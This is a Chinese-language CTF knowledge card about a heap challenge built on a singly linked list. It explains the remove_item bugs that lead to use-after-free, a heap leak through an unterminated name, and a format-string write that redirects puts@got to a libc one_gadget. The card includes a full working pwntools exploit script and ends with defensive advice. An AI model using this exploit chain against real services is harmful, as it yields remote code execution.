---
id: binary-pwn-heap-singly-linked-list-remove-bugs-uaf-format-string-got-onegadget
title: 单向链表订单菜单堆题：remove_item 删 0 号清空 head/tail 不重赋、删尾 free(tail)、next 不清空、index 不校越界四处缺陷造成 UAF 并可越界 free order 结构体；24 字节 item 名无 NUL 泄 next_item 堆地址，view_order 的 printf(format) 格式串把 puts@got.plt 改成 one_gadget
type: scenario
domain: binary
path: binary/pwn/heap
technique: singly-linked-list-remove-bugs-uaf-name-leak-format-string-got-onegadget
tags:
- pwn
- heap
- linked-list
- double-free
- uaf
- format-string
- got-overwrite
- one-gadget
- heap-leak
- non-stack-format-string
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1346
  verified_at: '2026-12-17T05:08:32+08:00'
  notes: 已对照原文全文与图04/05核对：struct order/item、remove_item 四处缺陷（删0清空 head/tail 不重赋、删尾 free(tail)、next 不清、index 不校越界）、add_name malloc(0x20) UAF、24 字节 item 名无 NUL 连接 next_item 泄堆（图04 DEBUG Received 0xd7 bytes）、view_order 的 printf(format) 非栈上格式串、EXP 各步（heap_addr-0x70、remove_item(3) 越界 free order、伪造 order{free@got,count=5}、puts@got.plt→one_gadget 0x45216）与原文一致。已按规则把 PoC 中 ELF 文件名的题目名改为中性 ./challenge（知识卡与 staging 草稿同步）。未设 affected_versions；未执行 PoC。
url: /docs/binary/pwn/heap/binary-pwn-heap-singly-linked-list-remove-bugs-uaf-format-string-got-onegadget/
draft: false
kb_aliases:
- 单链表 remove_item 漏洞
- 删 head 清空 head/tail
- 越界 index 删 order 结构体
- item 名 24 字节泄露堆地址
- add_name UAF 复用 item
- view_order 格式化字符串
- 链表题格式化字符串 GOT
---

## 一句话结论

订单菜单用单向链表存 item：`struct order{head,tail,name,count}` 与 `struct item{char name[24]; item *next_item}`。`remove_item` 有四处缺陷——删 0 号时 `free(head)` 后把 head/tail 整体清 0 且不指向后继（再 add 后 head==tail 指向同一块）、删尾时直接 `free(a1->tail)`、删除后不清 `next_item`、index 不做 `count` 越界检查（沿被 UAF 改写的 next_item 链能一路走到 order 结构体并把它 free 掉）。`add_name` 的 `malloc(0x20)` 与 item 请求同尺寸，可在 free 后复用并改写 item 内容（UAF）；24 字节 item 名 `strncpy` 不写 NUL，打印时把 `next_item` 堆指针一起带出泄露堆地址；`view_order` 的 `printf(format)`（format 即 item 名）提供格式化字符串写，最终把 `puts@got.plt` 改成 one_gadget。

## 原理

- **保护与结构**：checksec 为 `amd64-64-little`、Partial RELRO、Canary found、NX enabled、No PIE (0x400000)。
  ```c
  struct order { struct item *head; struct item *tail; char *name; __int64 count; };
  struct item  { char name[24]; struct item *next_item; };
  ```
- **add_name**：`a1->name = malloc(0x20); fgets(a1->name, 32, stdin);`——能读 31 字符 + 结尾 NUL，分配请求与 item 相同（0x20）。
- **add_item**：`dest = malloc(0x20); strncpy(dest, (&options)[v3], strlen((&options)[v3]));`——options 中 `"Peppercorn Mushroom Melt"` 恰 24 字符，正好把 `char name[24]` 填满且不写 NUL，后再无终止符，8 字节 `next_item` 直接接在字符串后面被一起打印。随后 `if (a1->head) a1->tail->next_item = dest; else a1->head = dest; a1->tail = dest; ++a1->count;`。
- **remove_item 的四处缺陷**（反编译节选）：
  ```c
  scanf("%d%*c", &v2);
  if (v2 >= 0) {
    ptr = a1->head; v5 = 0;
    if (v2 || !ptr || v2) {                       // v2==0 且 head 非空时走 else
      for (i = 0; ptr && i != v2; ++i) { v5 = ptr; ptr = ptr->next_item; }
      if (ptr && i == v2) {
        if (LODWORD(a1->count) - 1 == v2) {       // 删尾：free(a1->tail) 而非 ptr
          free(a1->tail); a1->tail = v5;
        } else { v5->next_item = ptr->next_item; free(ptr); }
        --LODWORD(a1->count);
      }
    } else { free(ptr); *(_OWORD *)&a1->head = 0uLL; --LODWORD(a1->count); }
  }
  ```
  1. 删 0 号：`free(ptr)` 后 `*(_OWORD *)&a1->head = 0` 把 head 和 tail 一起清 0，不把 head 重新指向后继；之后 add_item 见 head 为空就把 head 与 tail 都设为新节点 → head==tail 指向同一块，后续删除可再次 free 同一块（double free）。
  2. 删最后一项（`v2 == count-1`）：直接 `free(a1->tail)` 并把 tail 设为前驱 v5。
  3. 两个删除分支都不清空被删节点的 `next_item`：链表仍穿过已释放的 chunk → UAF 链。
  4. 检查 index 时只看 `v2 >= 0`，不比较 `v2` 与 count；遍历循环只依赖 next_item，若 next_item 被 UAF 改过就能走到任意节点（例如 order 结构体本身）并被 free。
- **view_order 的格式化字符串**：
  ```c
  if (a1->name) { snprintf(&s, 0x28uLL, "Name: %s\n", a1->name); printf("%s", &s); }
  format = (char *)a1->head;
  for (i = 0; SLODWORD(a1->count) > (signed int)i; ++i) {
    printf("Item #%d: ", i);
    printf(format);                                   // format 来自堆上的 item 名
    putchar(10);
    format = (char *)*((_QWORD *)format + 3);         // 取 next_item 作为下一个 format
  }
  ```
  format 来自堆上的 item，不是栈上缓冲区（“非栈上格式化字符串”，参数要往栈上找），因此需要先用 UAF 把指针/地址布到栈上的位置参数槽；循环次数由被伪造的 count 控制。
- **利用链（按原文顺序）**：
  1. 堆泄露：`add_item(3); add_item(3); view_order()`。首个 item 名 24 字符无 NUL，printf 接着读出 `next_item` 指针字节 → `heap_addr = leak - 0x70`。
  2. 删最后一个 item（`add_item(3)` 后 `remove_item(2)`，count=3 时 index 2 是最后一项）→ `free(a1->tail)` 但 item1->next_item 仍指向被释放块；`add_name('a'*24 + p64(heap_addr+0x10)[:-1])` 复用该块并把 next_item 改成 order 结构体地址（heap+0x10），链表变成 item0 → item1 → 复用块 → order。
  3. 用三次 add_name 准备格式化字符串 payload 并接好 next_item：`%{puts_got}c%16$n`（next=heap+0x100）、`%{puts_got+1}c%47$n`（next=heap+0x40）、`'c'*24`（next=heap+0xd0）——把 puts@got.plt 的地址值写入栈中的位置参数槽，供后面的 `%24$hhn` / `%52$hn` 引用。
  4. `remove_item(3)`：此时 count 只有 2，index 3 越界 → 遍历经 item0 → item1 → 复用块 走到 order 结构体（i==3）→ 走到 else 分支 `v5->next_item = ptr->next_item; free(ptr)` 把 order 结构体 free 掉。
  5. `add_name(p64(heap+0x130)+p64(heap+0x100)+p64(elf.got['free'])+p64(5)[:-1])` 复用被 free 的 order 结构体，伪造 `order{head=heap+0x130, tail=heap+0x100, name=free@got, count=5}`。
  6. `view_order()`：`name=free@got` 使 `snprintf("Name: %s\n", name)` + `printf("%s")` 打出 free GOT 里的 libc 指针 → `libc.address = leak - libc.sym['free']`；随后 count=5 的 printf(format) 循环从 head=heap+0x130 沿 next_item 走，触发第 3 步布好的 `%n` 写入。
  7. 用 `remove_item(1)` 腾出节点，`add_name('%{byte1}c%24$hhn'.ljust(24,'d'))` 写入 one_gadget 低字节；再用 `remove_item(3)`（此时 v2==count-1，走删尾分支 free(a1->tail)）腾出节点，`add_name('%{byte2}c%52$hn'.ljust(24,'e')+p64(heap+0xd0)[:-1])` 写入 one_gadget 的第 2~3 字节（`byte1=one_gadget&0xff`，`byte2=(one_gadget&0xffff00)>>8`）。
  8. 再次 `view_order()` 触发 printf(format) → `puts@got.plt` 变成 one_gadget（libc 2.23 偏移 0x45216）。

## 触发条件

- 单向链表管理堆节点，删除函数有“删头清空 head/tail 不重赋 / 删尾 free(tail) / next 不清 / index 不校验上界”这类逻辑缺陷。
- 存在与 item 同尺寸（本例 0x20）的 `malloc` 写入入口（add_name），可在 free 后复用并改写被释放节点（UAF）。
- item 名定长且 `strncpy` 不写 NUL，打印时把 next_item 一并带出（堆泄露）。
- 打印路径有 `printf(user_item_name)` 格式化字符串漏洞，且可通过伪造 count/head/name 控制其迭代与输出（非栈上格式串需先往栈槽布地址）。
- Partial RELRO（GOT 可写）、No PIE（GOT 地址固定）；有 libc 泄露与 one_gadget 偏移（本例 libc 2.23）。

## 利用步骤

1. 逆 `order`/`item` 结构与四个函数，确认 remove_item 的四个缺陷与 add_name 同尺寸分配。
2. 堆泄露：两次 `add_item(3)`（24 字符名 "Peppercorn Mushroom Melt"）后 `view_order`，读 name 后紧跟的 next_item 指针，减 0x70 得 heap 基址。
3. 删最后一个 item，add_name 复用其块并把 next_item 指向 order 结构体（heap+0x10）。
4. 三次 add_name 写入两段 `%n` payload（`%{puts_got}c%16$n`、`%{puts_got+1}c%47$n`）与链节点，把 puts@got 地址值写进栈槽。
5. `remove_item(3)` 越界遍历并 free order 结构体；add_name 复用伪造 `order{head=heap+0x130, tail=heap+0x100, name=free@got, count=5}`。
6. `view_order()` 先借 name=free@got 泄 libc，再触发第一次 printf(format) 写栈槽。
7. 依次 remove_item(1)/add_name 写入 `%{byte1}c%24$hhn`、remove_item(3)/add_name 写入 `%{byte2}c%52$hn`。
8. 再 `view_order()` 触发 printf(format)，把 puts@got.plt 改成 one_gadget。

## PoC

```python
from pwn import *

p = remote('HOST', 9003)
elf = ELF('./challenge')
libc = ELF('./libc.so.6')   # 题给 libc 2.23，one_gadget 偏移 0x45216

def add_name(name):
    p.sendlineafter('>', '1')
    p.sendlineafter('name?\n', name)

def add_item(idx):
    p.sendlineafter('>', '2')
    p.sendlineafter('4. Dave\'s Single\n', str(idx))

def remove_item(idx):
    p.sendlineafter('>', '3')
    p.sendlineafter('remove\n', str(idx))

def view_order():
    p.sendlineafter('>', '4')

# 1) heap leak：24 字符 item 名无 NUL，接着打印 next_item
add_item(3)
add_item(3)
view_order()
p.recvuntil('Melt')
heap_addr = u64(p.recvuntil('\n')[:-1].ljust(8, '\x00')) - 0x70

# 2) 删最后一个 item，add_name 复用其块，next_item 指向 order 结构体
add_item(3)
remove_item(2)
add_name('a' * 24 + p64(heap_addr + 0x10)[:-1])

# 3) 两段 %n payload + 链，把 puts@got 地址写进栈槽
add_name('%{}c%{}$n'.format(elf.got['puts'], 16).ljust(24, 'a') + p64(heap_addr + 0x100)[:-1])
add_name('%{}c%{}$n'.format(elf.got['puts'] + 1, 47).ljust(24, 'b') + p64(heap_addr + 0x40)[:-1])
add_name('c' * 24 + p64(heap_addr + 0xd0)[:-1])

# 4) 越界 index 3：沿链走到 order 结构体并 free
remove_item(3)

# 5) 复用 order 结构体，伪造 name=free@got 与 count=5
add_name(p64(heap_addr + 0x130) + p64(heap_addr + 0x100) + p64(elf.got['free']) + p64(5)[:-1])
view_order()
libc.address = u64(p.recvuntil('\x7f')[-6:].ljust(8, '\x00')) - libc.sym['free']
one_gadget = libc.address + 0x45216

# 6) 换入 one_gadget 低字节 / 第 2~3 字节的格式化串
byte1 = one_gadget & 0xff
byte2 = (one_gadget & 0xffff00) >> 8
remove_item(1)
add_name('%{}c%{}$hhn'.format(byte1, 24).ljust(24, 'd'))
remove_item(3)
add_name('%{}c%{}$hn'.format(byte2, 52).ljust(24, 'e') + p64(heap_addr + 0xd0)[:-1])
view_order()
p.interactive()
```

## 变体与关联

- 关联：[[ctf-pwn-singly-linked-list-fastbin-dup-bss-head-arbitrary-rw-freehook-system]]（同是单向链表堆题，但走 fastbin dup 打 BSS 链表头 + free@GOT→system，与本题的 remove_item 缺陷/UAF/格式化字符串链不同）、[[binary-pwn-heap-hacknote-content-overlaps-struct-funcptr]]（UAF 复用覆盖结构体函数指针）、[[binary-pwn-format-string-nonstack-pointer-chain-got-overwrite]]（非栈上格式化字符串的指针链思路）、[[binary-pwn-format-string-got-hijack]]（通用 GOT 覆写）。
- 变体：删除缺陷的具体组合因题而异（头指针不复位、tail 处理错、未清 next、无界 index 是常见四种）；堆泄露可来自无 NUL 的名字、指针字段被 `%s`/`printf` 带出；格式化字符串在堆上时先用 `%n` 把 GOT 地址写进栈上的参数槽，再借槽当指针写 GOT。
- 边界：item 名长度不足 24 时 `strncpy` 会补 NUL，泄不出指针；`fgets(name, 32)` 最多 31 字符，`24 + 7` 字节指针刚好放下；one_gadget 需满足约束；有 tcache 的 glibc 版本复用顺序（LIFO）可能不同。

## 检测与防御

- 删除节点时正确更新 head/tail 并清空 next_item；校验 index 在 `[0, count)` 内；分配结构体前清零；名字拷贝用 `strncpy` 后补 NUL 或 `snprintf`。
- 打印用户字符串时用 `printf("%s", x)` 而非 `printf(x)`；开启 Full RELRO、PIE、canary。
